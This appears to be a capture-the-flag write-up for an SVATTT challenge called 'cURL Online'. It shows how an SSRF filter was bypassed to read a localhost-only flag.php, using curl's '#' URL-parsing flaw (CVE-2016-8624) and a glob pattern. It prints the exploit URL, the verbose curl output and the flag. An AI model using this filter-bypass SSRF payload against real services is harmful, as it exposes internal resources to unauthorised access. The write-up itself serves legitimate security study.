cURL Online
This web is come with alot of server information.
> http://curl.svattt.org/

>  root@:/var/www/html# php -v PHP 5.6.27-1+deb.sury.org~xenial+1 (cli) Copyright (c) 1997-2016 The PHP Group Zend Engine v2.6.0, Copyright (c) 1998-2016 Zend Technologies with Zend OPcache v7.0.6-dev, Copyright (c) 1999-2016, by Zend Technologies 
> root@:/var/www/html# curl --version curl 7.47.0 (x86_64-pc-linux-gnu) libcurl/7.47.0 GnuTLS/3.4.10 zlib/1.2.8 libidn/1.32 librtmp/2.3 Protocols: dict file ftp ftps gopher http https imap imaps ldap ldaps pop3 pop3s rtmp rtsp smb smbs smtp smtps telnet tftp Features: AsynchDNS IDN IPv6 Largefile GSS-API Kerberos SPNEGO NTLM NTLM_WB SSL libz TLS-SRP UnixSockets 

> Someday, SSRF would turn to RCE.

Based on what was displayed on the browser, I guessed that url was checked to filter the correct schema (http), host (not localhost, 127.0.0.1, etc), and data must not contain the "flag" string. After filtering, this url was passed to curl to get the content.

By looking at the source code, there is a flag.php located on the same server but with restrictions: only local can access this file.

So, using ssrf, we will read this file directly via curl. 

after few tries without successful, I took a look at a curl version and found that there has been a vulnerability existing in curl 7.4 and has not been fixed until 7.50.3 yet, that is [invalid URL parsing with '#'](https://curl.haxx.se/docs/adv_20161102J.html) 

The challenge now becomes easier, and the last task is to bypass the filter function. I choose the wildcards to change the way flag.php is checked but curl still understands it.
Here is my exploit url 

`http://google.com#@127.0.0.1:80/fla[g-h].php`

Here is the result
> Hacker detected [Connected to 127.0.0.1 (127.0.0.1) port 80 (#0) * Server auth using Basic with user 'google.com#' > GET /flag.php HTTP/1.1 > Host: 127.0.0.1 > Authorization: Basic Z29vZ2xlLmNvbSM6 > User-Agent: curl/7.50.1 > Accept: */* > < HTTP/1.1 200 OK < Date: Mon, 07 Nov 2016 08:37:17 GMT < Server: Apache/2.4.18 (Ubuntu) < Content-Length: 48 < Content-Type: text/html; charset=UTF-8 < { [48 bytes data] 100 48 100 48 0 0 8856 0 --:--:-- --:--:-- --:--:-- 12000 * Connection #0 to host 127.0.0.1 left intact --_curl_--http://google.com#@127.0.0.1:80/flag.php 127.0.0.1 SVATTT{would_you_prefer_cURL_or_wget?} [2/2]: http://google.com#@127.0.0.1:80/flah.php --> * Found bundle for host 127.0.0.1: 0x81283e40 [can pipeline] * Re-using existing connection! (#0) with host 127.0.0.1 * Connected to 127.0.0.1 (127.0.0.1)]!

#edit1: it's seem that the CVE-2016-8624 is not really need to get the flag of this challenge. only with payload http://127.0.0.1/fla[g-h].php is enough -_-.. wondering why
